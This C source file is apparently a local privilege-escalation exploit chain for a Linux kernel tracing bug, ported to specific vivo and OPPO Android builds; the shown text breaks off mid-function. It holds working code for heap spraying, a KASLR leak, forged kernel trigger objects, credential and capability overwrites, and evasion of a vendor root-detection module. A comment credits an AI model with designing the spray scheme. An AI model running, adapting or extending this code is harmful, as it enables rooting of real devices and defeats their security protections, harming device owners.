// CVE-2026-99235 chain — port to 5.15.197 (arm64).
// Built-in link constants are the vivo V2338A 5.15.197 build; other builds with
// the same BTF layout (e.g. OPPO PJW110 / 5.15.197-android13-8-o) are selected
// through an extended profile carrying L2/import symbols and vermagic.
// Offsets: /sys/kernel/btf/vmlinux of this kernel. Symbol addresses: leaked KASLR
// slide + link-time addresses extracted from boot.img (see tools/).
//
// Modes: profile slide mkprofile probe walkdbg selftest chain w8 dump spray
#include "../engine/engine.h"
#include "profile99235.h"

#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT     47
#define PR_CAP_AMBIENT_RAISE 2
#endif
#ifndef PR_SET_NO_NEW_PRIVS
#define PR_SET_NO_NEW_PRIVS 38
#endif

#define TR      "/sys/kernel/tracing"
#define POW     TR "/events/power/suspend_resume/trigger"
#define RSS     TR "/events/kmem/rss_stat/trigger"
#define SYN     TR "/synthetic_events"
#define TRACEF  TR "/trace"
#define ENABLE  TR "/events/kmem/rss_stat/enable"
#define TON     TR "/tracing_on"
static int g_npair, g_cur;
#define VR_DETECT        0x2eccUL	/* 99491 profile: vr_off */
#define VR_CREDCHK       0x09fcUL	/* 99491 profile: cred_off */
static volatile sig_atomic_t g_sig;
static void on_sig(int sig)
{
	g_sig = sig;
	stage("SIGNAL %d caught", sig);
	_exit(128 + sig);
}

/* ---------- 5.15.197 BTF offsets ---------- */
#define HTD_EVENT_FILE  0x0E0
/* struct hist_trigger_data (BTF size 0x7E8, kmalloc-2048): the delete side
 * walks this object, so the fake image has to be complete, not just the
 * event_file chain.  Offsets below are verbatim from btf_offsets.py. */
#define HTD_FIELDS      0x000	/* fields[HIST_FIELDS_MAX=22] */
#define HTD_FIELDS_MAX  22
#define HTD_NVALS       0x0B0
#define HTD_NKEYS       0x0B4
#define HTD_NFIELDS     0x0B8
#define HTD_NVARS       0x0BC
#define HTD_NVARSTR     0x0C0
#define HTD_KEYSZ       0x0C4
#define HTD_SORTK       0x0C8
#define HTD_NSORTK      0x0D8
#define HTD_ATTRS       0x0E8
#define HTD_MAP         0x0F0
#define HTD_ENABLE_TS   0x0F8
#define HTD_REMOVE      0x0F9
#define HTD_VARREFS     0x100
#define HTD_NVARREF     0x180
#define HTD_ACTIONS     0x188
#define HTD_NACT        0x1C8
#define HTD_FIELDVARS   0x1D0
#define HTD_NFVAR       0x3D0
#define HTD_NFVARSTR    0x3D4
#define HTD_FVHISTS     0x3D8
#define HTD_NFVH        0x5D8
#define HTD_SAVEVARS    0x5E0
#define HTD_NSAVEVAR    0x7E0	/* past PAYLOAD_LEN: uncontrolled spray tail; never walk it */
#define HTD_SIZE        0x7E8
#define TEF_CALL        0x010
#define TEF_TR          0x028
#define TEF_TRIGGERS    0x038
#define TEC_CLASS       0x010
#define TEC_TP          0x018
#define TCL_SYSTEM      0x000
#define TCL_PROBE       0x008
#define TCL_REG         0x018
#define TCL_FIELDS      0x030
#define TP_SCKEY        0x018
#define TP_ITER         0x028
#define TP_FUNCS        0x040
#define EVD_CMDOPS      0x018
#define EVD_PRIV        0x030
#define EVD_LIST        0x040
#define EVD_NAME        0x050
#define EVD_NAMED       0x058
#define T_TASKS         0x4D0
#define T_PID           0x5D8
#define T_REAL_CRED     0x790
#define T_CRED          0x798
#define C_CAP_INH       0x28
#define C_CAP_PERM      0x30
#define C_CAP_EFF       0x38
#define C_CAP_BSET      0x40
#define C_CAP_AMB       0x48
#define C_SECURITY      0x78
#define C_USER          0x80
#define C_USER_NS       0x88
#define C_UCOUNTS       0x90
#define C_GROUP         0x98
#define CAPFULL         0x1ffffffffffUL
/* vr.ko kills a process whose uid/euid is 0 unless cred->user+0x50 == uid;
 * 99491 avoids it with a fixed non-zero uid and a small capability set */
#define FAKE_UID        0x000e0005U
#define FAKE_CAPS       0xe00050005UL

#define PAYLOAD_LEN     1600	/* + shared_info -> kmalloc-2048 (measured) */
#define TRIG_OFF        0x290	/* fabricated event_trigger_data, self-linked */
#define TRIG_LEN        0x70
/* Guard node: sits FIRST in the fake file->triggers list.  Its ->filter is
 * non-NULL, so update_cond_flag() (which walks the list again after the real
 * node was list_del_rcu'd) breaks on the very first iteration instead of
 * following the stale head -> real file->triggers -> container_of(garbage)
 * chain that self-loops and pins a CPU. */
#define GUARD_OFF       0x190
#define GUARD_LEN       0x70
#define FCMD_OFF        0x4D0	/* fake struct event_command for the guard */
#define EVD_FILTER      0x020
#define EVD_OPS         0x010
#define EC_TRIGGER_TYPE 0x018
#define ETO_FREE        0x010	/* struct event_trigger_ops: func/init/free/print (BTF) */
#define OPS_OFF         0x3E0	/* fake event_trigger_ops; field_var_hists[] is disabled */
#define SELFTEST_OFF    0x4C0
#define CRED_OFF        0x400
#define MAGIC           0x4142434445464748UL
#define NPAIR           24
static int g_hand_pairs[NPAIR][2];	/* parent's persistent pairs (post-fire handover) */

/* ---------- small helpers ---------- */
/* kmalloc-2048 has per-CPU freelists: the htd is freed on whatever CPU runs
 * the trigger write, so the spray must allocate on that same CPU or it will
 * pull from a different freelist and never take the slot. */

/* Choose the CPU by measurement, not by index: a little or throttled core
 * makes every syscall of the spray slow (measured 60x on this device), but we
 * still need free+alloc on ONE cpu for the per-CPU kmalloc-2048 freelist. */
static int pick_fast_cpu(void)
{
	/* measured: a fresh unpinned process reads in 37ms while the same work
	 * inside a pinned one takes 1.2s - the benchmark picks a core that looks
	 * idle at sample time and is throttled right after.  Off unless asked. */
	if (!getenv("EK_PIN")) return sched_getcpu();
	cpu_set_t allowed, one;
	int cpu, best = -1;
	long best_us = 1L << 40;
	struct timespec a, b;

	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof allowed, &allowed) != 0) return -1;
	for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		int i;
		long us;
		if (!CPU_ISSET(cpu, &allowed)) continue;
		CPU_ZERO(&one);
		CPU_SET(cpu, &one);
		if (sched_setaffinity(0, sizeof one, &one) != 0) continue;
		clock_gettime(CLOCK_MONOTONIC, &a);
		for (i = 0; i < 2000; i++) (void)syscall(SYS_getpid);
		clock_gettime(CLOCK_MONOTONIC, &b);
		us = (b.tv_sec - a.tv_sec) * 1000000L + (b.tv_nsec - a.tv_nsec) / 1000;
		if (us < best_us) { best_us = us; best = cpu; }
	}
	if (best >= 0) {
		CPU_ZERO(&one);
		CPU_SET(best, &one);
		sched_setaffinity(0, sizeof one, &one);
	}
	if (g_timing) printf("  cpu: picked %d (%ldus/2000 syscalls)\n", best, best_us);
	return best;
}


/* Hold-and-capture sprayers (2026-12-15).
 *
 * Scheme proposed by GLM-5.4 (zai-org/GLM-5.4) while optimizing hit rate.
 *
 * Device fact (cmdline): rcu_nocbs=0-7 rcupdate.rcu_expedited=1.  The htd's
 * kfree() therefore runs inside an rcuo kthread that is NOT pinned, so after
 * del_h1 the object lands on ANY cpu's kmalloc-2048 freelist at an
 * unpredictable moment (ms to 100s of ms under load).  The old scheme waited
 * a fixed time and then swept cpus one by one with a ~100ms-1.6s read per
 * cpu, leaving the slot exposed to foreign kmalloc-2k allocations for most
 * of that window.
 *
 * New scheme: one nice(19) child per cpu cycles its datagram queue between
 * qlo (224 by default) and qhi (400) - recv(8)/send(16) while below qhi and
 * one recv at a time while draining above qlo.  SLUB is LIFO, so whatever
 * object is freed on that cpu - ours or anyone else's - is re-allocated by
 * that child within microseconds and stays in its queue.  The parent polls
 * pay+0xE0 with the cheap pfast reader (no htd allocation), and FREEZES
 * every child the moment our payload shows up, so the holder stops cycling
 * and the slot cannot be recycled any more.  Only then does it run the
 * (slow) full verification and the fire.
 *
 * Signals: SIGUSR1 = freeze (stop cycling, keep the queue), SIGUSR2 = resume,
 * SIGTERM = exit (closes the queue on that cpu). */
struct sprayer {
	pid_t pid;
	int cpu;
	int go[2];		/* parent -> child start signal */
	int frozen;
};

static int g_spin_fill = 400;	/* per-cpu queue high-water mark (EK_SPINQ) */
static int g_spin_hits;		/* preps won by the spinning children */
static int g_spin_polls;	/* polls spent in those preps */
static int g_spin_late;		/* preps where the slot was captured before "go" */
static struct sprayer *g_live_sp;	/* the frozen set of the current prep */
static int g_live_n;
static pid_t g_parked[128];	/* frozen holder children: the payload they hold may BE the live cred */
static int g_parked_n;
static void sprayers_park(struct sprayer *sp, int n)
{
	int i;
	for (i = 0; i < n; i++) if (sp[i].pid > 0 && g_parked_n < 128) g_parked[g_parked_n++] = sp[i].pid;
	g_live_sp = NULL; g_live_n = 0;
}

static volatile sig_atomic_t g_frz;
static void on_frz(int sig) { g_frz = (sig == SIGUSR1); }
static void on_term(int sig) { _exit(0); }

/* Child protocol.
 *   go   -> phase A: one-shot drain-fill of F skbs (pure allocation, no
 *           receive: this is the only pattern guaranteed to pull a slab out of
 *           a per-cpu partial list), then hold (self-freeze).
 *   SIGUSR2 -> phase B: grow/shrink rounds between Q_lo and Q_hi.  Each step
 *           receives 8 and sends 16, so the queue keeps growing by 8 while the
 *           8 just-freed objects are taken straight back (LIFO).  Captured
 *           objects sit in the newest part of the queue and survive the
 *           shrink to Q_lo because Q_hi - Q_lo < Q_lo.
 *   SIGUSR1 -> hold (pause; queue intact)   SIGTERM -> exit. */
static int g_fill_n = 2300;	/* phase-A sends per cpu (EK_FILL) */
static int g_qlo = 1300, g_qhi = 2300;

static void sprayer_child(int cpu, int go_rd, const void *pl, size_t len, int fill)
{
	cpu_set_t one;
	int pair[2], big = 8 << 20, b, fails = 0, len_q = 0;
	char junk[2048];
	volatile sig_atomic_t *frz = &g_frz;

	close(1);	/* keep stdout quiet */
	CPU_ZERO(&one);
	CPU_SET(cpu, &one);
	sched_setaffinity(0, sizeof one, &one);
	nice(19);	/* yield to the parent's reads and to the rcuo kthread */
	signal(SIGUSR1, on_frz);
	signal(SIGUSR2, on_frz);
	signal(SIGTERM, on_term);
	signal(SIGPIPE, SIG_IGN);
	if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) < 0) _exit(1);
	setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF, &big, sizeof big);
	setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF, &big, sizeof big);
	{
		char c;
		if (read(go_rd, &c, 1) != 1) _exit(0);
	}
	/* Keep grow/shrink cycling from the moment of "go": the htd's kfree can
	 * land many ms - on a loaded phone seconds - after del_h1 (the delete
	 * path does synchronize_rcu() + tracepoint_synchronize_unregister()
	 * before kfree()), so a child that fills once and then holds misses every
	 * late free.  The parent freezes the holders as soon as the slot shows our
	 * payload. */
	for (;;) {
		int k;
		if (*frz) { while (pause(), *frz) {} continue; }
		if (len_q < g_qhi) {
			for (k = 0; k < 8; k++) {
				if (recv(pair[1], junk, sizeof junk, MSG_DONTWAIT) > 0) len_q--;
				else break;
			}
			for (k = 0; k < 16; k++) {
				if (send(pair[0], pl, len, MSG_DONTWAIT) == (ssize_t)len) len_q++;
				else { if (errno == EINTR) k--; else break; }
			}
			fails = 0;
			continue;
		}
		if (len_q > g_qlo) {
			if (recv(pair[1], junk, sizeof junk, MSG_DONTWAIT) > 0) len_q--;
			else if (errno != EAGAIN) { if (++fails > 1000) break; usleep(1000); }
			continue;
		}
		usleep(500);
	}
	_exit(0);
}

static int sprayers_start(struct sprayer *sp, int *np, const void *pl, size_t len, int fill)
{
	cpu_set_t allowed, one;
	int cpu, n = 0;
	char buf[64];

	if (getenv("EK_SPINQ")) g_spin_fill = atoi(getenv("EK_SPINQ"));
	if (read_str_file("/proc/sys/net/unix/max_dgram_qlen", buf, sizeof buf) == 0) {
		int ql = atoi(buf);
		if (ql > 64 && g_spin_fill > ql - 32) g_spin_fill = ql - 32;
	}
	if (fill <= 0) fill = g_spin_fill;
	g_fill_n = fill;
	g_qhi = fill; g_qlo = fill * 56 / 100;
	if (g_timing) printf("  sprayer: fill=%d qlo=%d qhi=%d\n", fill, g_qlo, g_qhi);
	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof allowed, &allowed) != 0) return -1;
	for (cpu = 0; cpu < CPU_SETSIZE && n < 8; cpu++) {
		int go[2];
		pid_t pid;
		if (!CPU_ISSET(cpu, &allowed)) continue;
		if (pipe(go) < 0) continue;
		pid = fork();
		if (pid == 0) {
			close(go[1]);
			sprayer_child(cpu, go[0], pl, len, fill);
			_exit(0);
		}
		close(go[0]);
		if (pid < 0) { close(go[1]); continue; }
		sp[n].pid = pid; sp[n].cpu = cpu; sp[n].go[1] = go[1]; sp[n].frozen = 0;
		n++;
	}
	*np = n;
	return n > 0 ? 0 : -1;
}

static void sprayers_go(struct sprayer *sp, int n)
{
	int i;
	for (i = 0; i < n; i++) { char c = 1; if (write(sp[i].go[1], &c, 1) != 1) {} }
}

static void sprayers_freeze(struct sprayer *sp, int n)
{
	int i;
	for (i = 0; i < n; i++) { if (sp[i].pid > 0 && !sp[i].frozen) { kill(sp[i].pid, SIGUSR1); sp[i].frozen = 1; } }
}

static void sprayers_resume(struct sprayer *sp, int n)
{
	int i;
	for (i = 0; i < n; i++) { if (sp[i].pid > 0 && sp[i].frozen) { kill(sp[i].pid, SIGUSR2); sp[i].frozen = 0; } }
}

static void sprayers_stop(struct sprayer *sp, int n)
{
	int i;
	if (g_live_sp == sp) { g_live_sp = NULL; g_live_n = 0; }
	for (i = 0; i < n; i++) {
		int st;
		if (sp[i].pid > 0) {
			kill(sp[i].pid, SIGTERM);
			while (waitpid(sp[i].pid, &st, 0) < 0 && errno == EINTR) {}
		}
		if (sp[i].go[1] >= 0) close(sp[i].go[1]);
		sp[i].pid = 0;
		sp[i].go[1] = -1;
		sp[i].frozen = 0;
	}
}

/* after the fire: hand the slot over to the parent's own (persistent)
 * sockets.  Child i exits -> its whole queue is freed on cpu i -> the
 * parent, pinned to cpu i, immediately re-sends the same number of skbs, so
 * the LIFO freelist hands the captured slot to a queue that lives as long
 * as this process (the pre-2026-12-15 behaviour).  Nothing references the
 * slot after the fire has returned, so a lost handover is harmless; the
 * caller reports it. */
static void sprayers_handover(struct sprayer *sp, int n, int pairs[][2], const void *pl, size_t len)
{
	cpu_set_t orig, one;
	int i, k;
	if (n <= 0) return;
	if (sched_getaffinity(0, sizeof orig, &orig) != 0) return;
	(void)k;
	for (i = 0; i < n; i++) {
		int st, sent = 0;
		if (sp[i].pid <= 0) continue;
		kill(sp[i].pid, SIGTERM);
		while (waitpid(sp[i].pid, &st, 0) < 0 && errno == EINTR) {}
		sp[i].pid = 0;
		if (sp[i].go[1] >= 0) close(sp[i].go[1]);
		sp[i].go[1] = -1;
		CPU_ZERO(&one);
		CPU_SET(sp[i].cpu, &one);
		if (sched_setaffinity(0, sizeof one, &one) != 0) continue;
		for (k = 0; k < g_qhi + 16; k++) {
			if (send(pairs[g_cur][0], pl, len, MSG_DONTWAIT) == (ssize_t)len) { sent++; continue; }
			if (sent >= g_fill_n) break;
			{
				int np[2];
				if (g_npair < NPAIR && socketpair(AF_UNIX, SOCK_DGRAM, 0, np) == 0) {
					int bs = 8 << 20;
					setsockopt(np[0], SOL_SOCKET, SO_SNDBUF, &bs, sizeof bs);
					setsockopt(np[1], SOL_SOCKET, SO_RCVBUF, &bs, sizeof bs);
					pairs[g_npair][0] = np[0];
					pairs[g_npair][1] = np[1];
					(g_npair)++;
					g_cur = g_npair - 1;
					if (send(pairs[g_cur][0], pl, len, MSG_DONTWAIT) == (ssize_t)len) sent++;
					else break;
				} else break;
			}
		}
	}
	sched_setaffinity(0, sizeof orig, &orig);
	if (g_live_sp == sp) { g_live_sp = NULL; g_live_n = 0; }
}

static void sprayers_release_all(void)
{
	int i, st;
	if (g_live_sp && g_live_n > 0) sprayers_stop(g_live_sp, g_live_n);
	for (i = 0; i < g_parked_n; i++) {
		if (g_parked[i] > 0) {
			kill(g_parked[i], SIGTERM);
			while (waitpid(g_parked[i], &st, 0) < 0 && errno == EINTR) {}
		}
	}
	g_parked_n = 0;
}


/* SysV message bodies are kmalloc(len) and stay allocated until received:
 * a 1600-byte message is a kmalloc-2048 object whose bytes we fully control.
 * The AF_UNIX datagram path on this kernel does not allocate there at all
 * (measured: 3520 sends never touched the freed slot). */
static int g_msgq[4096];
static int g_msgq_n;

static int msg_spray(const void *pl, size_t len, int nq, int per_q)
{
	struct { long mtype; char mtext[PAYLOAD_LEN]; } msg;
	int i, j, made = 0;

	memset(&msg, 0, sizeof msg);
	msg.mtype = 1;
	memcpy(msg.mtext, pl, len < PAYLOAD_LEN ? len : PAYLOAD_LEN);
	for (i = 0; i < nq && g_msgq_n < 4096; i++) {
		int q = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
		if (q < 0) break;
		g_msgq[g_msgq_n++] = q;
		for (j = 0; j < per_q; j++)
			if (msgsnd(q, &msg, len, IPC_NOWAIT) == 0) made++;
			else break;
	}
	return made;
}

static void msg_cleanup(void)
{
	int i;
	for (i = 0; i < g_msgq_n; i++) msgctl(g_msgq[i], IPC_RMID, NULL);
	g_msgq_n = 0;
}


/* active object count of kmalloc-2k: lets us see when the freed htd really
 * lands on the freelist instead of guessing */
static const char *tstamp(void)
{
	static char b[32];
	time_t t = time(NULL);
	struct tm tm;
	localtime_r(&t, &tm);
	strftime(b, sizeof b, "%H:%M:%S", &tm);
	return b;
}

static long slab2k(void)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[512], nm[64];
	if (!f) return -1;
	while (fgets(line, sizeof line, f)) {
		long ac, tot, objsz;
		if (sscanf(line, "%63s %ld %ld %ld", nm, &ac, &tot, &objsz) == 4 &&
		    !strcmp(nm, "kmalloc-2k")) { fclose(f); return ac; }
	}
	fclose(f);
	return -1;
}


/* SLUB hands out the most recently freed object first on the *same* cpu, so
 * pin only for the del_h1 -> first send window (microseconds), then restore
 * the full mask: pinning for the whole prep is what made reads 40x slower. */

static int g_vr_patched;
static const char *g_modargs = "allow_shell=1 bundled=1";
static unsigned char *g_img;
static size_t g_imglen;

/* Resolve a module-internal variable's runtime offset from the .ko we loaded:
 * section layout (text -> ro -> ro_after_init -> rw) plus st_value.  Hardcoded
 * offsets only ever matched one build; this works for any module. */
static unsigned long mod_var_off(const char *want)
{
	const unsigned char *b = (const unsigned char *)g_img;
	static unsigned char *filebuf;
	unsigned long shoff = 0, symoff = 0, symsize = 0, strtab = 0;
	unsigned long shstrtab = 0;
	unsigned long pos = 0, off[4];
	static unsigned long secoff[256];
	unsigned int shentsize = 0, shnum = 0, shstrndx = 0, i;
	int g;

	if (!b) {
		/* a fresh process has no prepared image: parse the .ko from disk */
		const char *path = getenv("EK_KO") ? getenv("EK_KO") : "/data/local/tmp/kernelsu-332.ko";
		int fd = open(path, O_RDONLY);
		if (fd < 0) return 0;
		filebuf = malloc(4 << 20);
		if (!filebuf) { close(fd); return 0; }
		{
			ssize_t n = read(fd, filebuf, 4 << 20);
			close(fd);
			if (n < 0x40) return 0;
			g_imglen = (size_t)n;
		}
		b = filebuf;
	}
	if (!b || g_imglen < 0x40) return 0;
	if (b[0] != 0x7f || b[1] != 'E' || b[2] != 'L' || b[3] != 'F') return 0;
	memcpy(&shoff, b + 0x28, 8);
	memcpy(&shentsize, b + 0x3a, 2);
	memcpy(&shnum, b + 0x3c, 2);
	memcpy(&shstrndx, b + 0x3e, 2);
	if (!shoff || !shnum || shnum > 200 || shentsize < 64) return 0;
	if (shstrndx >= shnum) return 0;
	{
		const unsigned char *sh = b + shoff + (unsigned long)shstrndx * shentsize;
		memcpy(&shstrtab, sh + 0x18, 8);
	}
	if (!shstrtab || shstrtab >= g_imglen) return 0;
	for (i = 0; i < shnum; i++) secoff[i] = 0;

	/* Layout: text(0) -> ro(1) -> ro_after_init(2) -> rw(3), mirroring
	 * kernel/module.c: get_offset() aligns each section with sh_addralign
	 * (not a forced 8), .init* sections go to init_layout, and with
	 * CONFIG_STRICT_MODULE_RWX each core group ends page-aligned.  Missing
	 * these made ksu_cred/cached_su_sid point at the wrong .bss bytes. */
	for (g = 0; g < 4; g++) {
		unsigned long cur = pos;
		for (i = 0; i < shnum; i++) {
			const unsigned char *sh = b + shoff + (unsigned long)i * shentsize;
			unsigned long flags = 0, sz = 0, al = 0, a;
			unsigned int nameoff = 0;
			int grp;
			memcpy(&nameoff, sh, 4);
			memcpy(&flags, sh + 8, 8);
			memcpy(&sz, sh + 0x20, 8);
			memcpy(&al, sh + 0x30, 8);
			if (!(flags & 2) || (flags & 0x200000 && g == 3)) continue;	/* SHF_ALLOC */
			if (!strncmp((const char *)(b + shstrtab + nameoff), ".init", 5))
				continue;	/* init_layout, not core_layout */
			if (flags & 4) grp = 0;
			else if (flags & 0x200000) grp = 2;
			else if (flags & 1) grp = 3;
			else grp = 1;
			if (grp != g) continue;
			a = al ? al : 1;
			cur = (cur + a - 1) & ~(a - 1);
			secoff[i] = cur;	/* this section's offset inside the image */
			cur += sz;
		}
		off[g] = pos;
		pos = cur;
		/* debug_align(): CONFIG_STRICT_MODULE_RWX page-aligns each core
		 * group (text, ro, ro_after_init, whole core).  For group 3 the
		 * alignment only affects later small-data sections, not our
		 * bss/data symbols. */
		if (g < 4) pos = (pos + 0xfffUL) & ~0xfffUL;
	}
	if (getenv("EK_DBG")) printf("  layout: text=0x%lx ro=0x%lx roai=0x%lx rw=0x%lx end=0x%lx\n",
				     off[0], off[1], off[2], off[3], pos);
	for (i = 0; i < shnum; i++) {
		const unsigned char *sh = b + shoff + (unsigned long)i * shentsize;
		unsigned int type = 0, link = 0;
		memcpy(&type, sh + 4, 4);
		if (type != 2) continue;
		memcpy(&symoff, sh + 0x18, 8);
		memcpy(&symsize, sh + 0x20, 8);
		memcpy(&link, sh + 0x28, 4);
		if (link < shnum) {
			const unsigned char *ls = b + shoff + (unsigned long)link * shentsize;
			memcpy(&strtab, ls + 0x18, 8);
		}
	}
	if (!symoff || !symsize || !strtab) return 0;
	{
		unsigned long k, n = symsize / 24;
		for (k = 0; k < n; k++) {
			const unsigned char *sym = b + symoff + k * 24;
			unsigned int nameoff = 0, shndx = 0;
			unsigned long val = 0;
			const char *nm;
			memcpy(&nameoff, sym, 4);
			memcpy(&shndx, sym + 6, 2);
			memcpy(&val, sym + 8, 8);
			if (!shndx || shndx >= shnum) continue;
			nm = (const char *)(b + strtab + nameoff);
			if (strncmp(nm, want, 48) != 0) continue;
			{
				const unsigned char *sh = b + shoff + (unsigned long)shndx * shentsize;
				unsigned long flags = 0;
				int grp;
				memcpy(&flags, sh + 8, 8);
				if (flags & 4) grp = 0;
				else if (flags & 0x200000) grp = 2;
				else if (flags & 1) grp = 3;
				else grp = 1;
				return secoff[shndx] + val;
			}
		}
	}
	return 0;
}

static int g_npair = 1;
static int g_cur = 0;	/* current socket pair used for spraying */
static int g_pair_ok[8];
static unsigned char *g_shm;	/* MAP_SHARED payload page for pre-forked sprayers */
static int g_saved_aff;
static cpu_set_t g_aff_backup;

static void pin_window_enter(void)
{
	int cpu = sched_getcpu();
	if (!getenv("EK_PINCPU")) { g_saved_aff = -1; return; }
	cpu_set_t one;
	if (cpu < 0) { g_saved_aff = -1; return; }
	if (sched_getaffinity(0, sizeof g_aff_backup, &g_aff_backup) != 0) { g_saved_aff = -1; return; }
	CPU_ZERO(&one);
	CPU_SET(cpu, &one);
	g_saved_aff = (sched_setaffinity(0, sizeof one, &one) == 0) ? cpu : -1;
}

static void pin_window_exit(void)
{
	if (g_saved_aff < 0) return;
	sched_setaffinity(0, sizeof g_aff_backup, &g_aff_backup);
	g_saved_aff = -1;
}

static int pin_here(void)
{
	int cpu = sched_getcpu();
	cpu_set_t set;
	if (cpu < 0) return -1;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof set, &set) != 0) return -1;
	return cpu;
}

static int pin_cpu_auto(void)
{
	cpu_set_t set;
	/* pinning to a fixed CPU made the whole chain ~60x slower on this
	 * device (scheduler parks it on a throttled core): only pin when asked */
	if (!getenv("EK_PIN")) return -1;
	int i, cpu = -1;
	CPU_ZERO(&set);
	/* the highest-numbered online CPU is the prime core on arm64; pinning to
	 * CPU 0 parks the whole chain on a busy little core (measured ~50x slower) */
	if (sched_getaffinity(0, sizeof set, &set) == 0)
		for (i = CPU_SETSIZE - 1; i >= 0; i--)
			if (CPU_ISSET(i, &set)) { cpu = i; break; }
	if (cpu < 0) cpu = 0;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof set, &set) != 0) return -1;
	return cpu;
}
/* unaccounted 2048-byte allocations: key payloads are kmemdup(GFP_KERNEL),
 * so they land in kmalloc-2k even when socket buffers are memcg-charged */
static int add_key_one(const void *pl, size_t len, int idx)
{
	char desc[40];
	snprintf(desc, sizeof desc, "ek%d_%d", (int)getpid(), idx);
	return (int)syscall(217 /* __NR_add_key */, "user", desc, pl, len, -2 /* KEY_SPEC_PROCESS_KEYRING */);
}

static void fire_page(void)
{
	void *p = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (p != MAP_FAILED) {
		*(volatile char *)p = 1;
		munmap(p, 0x1000);
	}
}
static void p64(unsigned char *b, unsigned off, unsigned long v) { memcpy(b + off, &v, 8); }
static void p32(unsigned char *b, unsigned off, unsigned v) { memcpy(b + off, &v, 4); }


/* a killed run can leave the hbv read-histogram behind, which makes every later
 * kr_batch fail; re-issue its own normalised command with '!' to drop it */
static void clean_hbv_hist(void)
{
	static char tb[4096], cmd[4300];
	char *line, *end;
	if (rf(RSS, tb, sizeof tb) <= 0) return;
	line = strstr(tb, "hist:keys=common_pid");
	if (!line) return;
	end = strchr(line, '\n');
	if (end) *end = 0;
	end = strstr(line, " [active]");
	if (end) *end = 0;
	snprintf(cmd, sizeof cmd, "!%s", line);
	wf(RSS, cmd);
	wf(SYN, "!hbv");
}

/* ---------- KASLR slide from the stack-trace ring buffer ---------- */
struct anchor { unsigned long link; unsigned size; };
static const struct anchor ANCH[] = {
	{0xffffffc00853df84UL, 0x1a8},	/* add_mm_rss_vec */
	{0xffffffc00853cb60UL, 0x9d4},	/* zap_pte_range */
	{0xffffffc00853c818UL, 0x348},	/* unmap_page_range */
	{0xffffffc00854aa2cUL, 0x12c},	/* unmap_vmas */
	{0xffffffc0085530e0UL, 0x2b4},	/* unmap_region */
	{0xffffffc0085522d0UL, 0x7cc},	/* __do_munmap */
	{0xffffffc008555018UL, 0x2e8},	/* __vm_munmap */
	{0xffffffc008554fbcUL, 0x5c},	/* __arm64_sys_munmap */
	{0xffffffc0080c0f64UL, 0x150},	/* invoke_syscall */
	{0xffffffc0080c0e6cUL, 0xf8},	/* el0_svc_common */
	{0xffffffc0080c0dd4UL, 0x98},	/* do_el0_svc */
	{0xffffffc009831f74UL, 0x84},	/* el0_svc */
	{0xffffffc009831e88UL, 0xec},	/* el0t_64_sync_handler */
	{0xffffffc008011494UL, 0x1bc},	/* el0t_64_sync */
};
#define NANCH (sizeof ANCH / sizeof ANCH[0])
static struct { unsigned long s; int n; } VOC[128];
static int nVOC;

static void vote(unsigned long s)
{
	int i;
	if (!s) return;
	for (i = 0; i < nVOC; i++) if (VOC[i].s == s) { VOC[i].n++; return; }
	if (nVOC < 128) { VOC[nVOC].s = s; VOC[nVOC].n = 1; nVOC++; }
}
static void leak_page(const unsigned char *buf, int len, int base)
{
	unsigned long commit;
	int o, end;
	if (base + 16 > len) return;
	memcpy(&commit, buf + base + 8, 8);
	o = base + 16;
	end = base + 16 + (int)commit;
	if (end > base + 4096) end = base + 4096;
	if (end > len) end = len;
	while (o + 4 <= end) {
		unsigned int hdr, tl, total;
		int p, data = 0;
		memcpy(&hdr, buf + o, 4);
		tl = hdr & 31;
		if (tl == 29) {
			if (o + 8 > end) break;
			memcpy(&total, buf + o + 4, 4); total += 4; p = o + 4;
		} else if (tl == 30 || tl == 31) {
			total = 8; p = o + 4;
		} else if (tl == 0) {
			if (o + 8 > end) break;
			memcpy(&total, buf + o + 4, 4); total += 4; data = 1; p = o + 8;
		} else {
			total = 4 + tl * 4; data = 1; p = o + 4;
		}
		if (total < 4 || o + (int)total > end) break;
		if (data && p + 16 <= o + (int)total) {
			unsigned short typ;
			memcpy(&typ, buf + p, 2);
			if (typ == 4) {
				int sz, i;
				memcpy(&sz, buf + p + 8, 4);
				if (sz > 0 && sz <= 32 && p + 16 + 8 * sz <= o + (int)total) {
					for (i = 0; i < sz; i++) {
						unsigned long c;
						unsigned k;
						memcpy(&c, buf + p + 16 + 8 * i, 8);
						if ((c >> 48) != 0xffff) continue;
						for (k = 0; k < NANCH; k++) {
							unsigned long al = g_anch_ok ? g_anch_link[k] : ANCH[k].link;
							unsigned long as = g_anch_ok ? g_anch_size[k] : ANCH[k].size;
							unsigned long delta = c - al, s2;
							if (delta < as) continue;
							s2 = delta & ~0x1fffffUL;
							if (!s2 || s2 > 0x4000000000UL) continue;
							if (delta - s2 >= as) continue;
							vote(s2);
						}
					}
				}
			}
		}
		o += total;
	}
}
static int leak_slide(void)
{
	int cpu, i, best = 0;
	unsigned long best_slide = 0;
	nVOC = 0;
	wf(RSS, "!stacktrace");
	if (wf(RSS, "stacktrace") < 0) { printf("leak: stacktrace trigger failed\n"); return -1; }
	wf_trunc(TRACEF, "");
	wf(ENABLE, "1\n");
	wf(TON, "1\n");
	for (i = 0; i < 8; i++) fire_page();
	usleep(50000);
	wf(ENABLE, "0\n");
	wf(TON, "0\n");
	wf(RSS, "!stacktrace");
	for (cpu = 0; cpu < 8; cpu++) {
		char path[128];
		unsigned char *buf;
		int fd, len = 0, base;
		snprintf(path, sizeof path, TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		buf = malloc(1 << 20);
		if (!buf) break;
		fd = open(path, O_RDONLY | O_NONBLOCK);
		if (fd >= 0) {
			ssize_t r;
			while ((r = read(fd, buf + len, (1 << 20) - len)) > 0) {
				len += r;
